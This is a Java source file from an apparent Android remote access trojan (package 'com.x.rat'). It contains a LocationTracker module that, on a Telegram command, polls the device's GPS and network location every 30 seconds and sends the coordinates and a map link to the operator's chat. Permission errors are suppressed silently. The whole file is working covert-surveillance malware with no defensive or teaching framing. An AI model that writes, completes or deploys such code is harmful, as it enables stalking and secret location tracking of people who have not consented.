package com.x.rat;

import android.content.Context;
import android.location.Location;
import android.location.LocationListener;
import android.location.LocationManager;
import android.os.Bundle;
import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.concurrent.atomic.AtomicBoolean;

public class LocationTracker implements LocationListener {

    private static LocationTracker instance;
    private final Context ctx;
    private final AtomicBoolean active = new AtomicBoolean(false);
    private Thread worker;

    private LocationTracker(Context c) { ctx = c.getApplicationContext(); }

    public static synchronized LocationTracker get(Context c) {
        if (instance == null) instance = new LocationTracker(c);
        return instance;
    }

    public boolean isActive() { return active.get(); }

    public void start(long chat, int minutes) {
        if (active.get()) { Telegram.sendText(chat, "already tracking"); return; }
        active.set(true);
        Telegram.sendText(chat, "tracking for " + minutes + " min");
        final long endAt = System.currentTimeMillis() + minutes * 60_000L;

        try {
            LocationManager lm = (LocationManager) ctx.getSystemService(Context.LOCATION_SERVICE);
            if (lm != null) {
                try {
                    lm.requestLocationUpdates(LocationManager.GPS_PROVIDER, 30_000L, 0, this);
                    lm.requestLocationUpdates(LocationManager.NETWORK_PROVIDER, 30_000L, 0, this);
                } catch (SecurityException ignored) {}
            }
        } catch (Exception ignored) {}

        worker = new Thread(() -> {
            while (active.get() && System.currentTimeMillis() < endAt) {
                try { Thread.sleep(30_000L); } catch (Exception ignored) {}
                Location l = lastKnown();
                if (l != null) {
                    String msg = String.format(
                        "loc: %.5f, %.5f\nacc: %.0fm\nprovider: %s\ntime: %s\nmap: https://maps.google.com/?q=%.5f,%.5f",
                        l.getLatitude(), l.getLongitude(), l.getAccuracy(),
                        l.getProvider(),
                        new SimpleDateFormat("HH:mm:ss").format(new Date(l.getTime())),
                        l.getLatitude(), l.getLongitude());
                    Telegram.sendText(chat, msg);
                }
            }
            stopAll();
            Telegram.sendText(chat, "tracking stopped");
        });
        worker.start();
    }

    public void stop(long chat) {
        active.set(false);
        Telegram.sendText(chat, "stopping...");
    }

    private void stopAll() {
        active.set(false);
        try {
            LocationManager lm = (LocationManager) ctx.getSystemService(Context.LOCATION_SERVICE);
            if (lm != null) lm.removeUpdates(this);
        } catch (Exception ignored) {}
    }

    private Location lastKnown() {
        try {
            LocationManager lm = (LocationManager) ctx.getSystemService(Context.LOCATION_SERVICE);
            if (lm == null) return null;
            Location best = null;
            for (String p : new String[]{LocationManager.GPS_PROVIDER, LocationManager.NETWORK_PROVIDER}) {
                try {
                    Location l = lm.getLastKnownLocation(p);
                    if (l != null && (best == null || l.getTime() > best.getTime())) best = l;
                } catch (SecurityException ignored) {}
            }
            return best;
        } catch (Exception e) { return null; }
    }

    @Override public void onLocationChanged(Location l) {}
    @Override public void onStatusChanged(String p, int s, Bundle b) {}
    @Override public void onProviderEnabled(String p) {}
    @Override public void onProviderDisabled(String p) {}
                                                   }
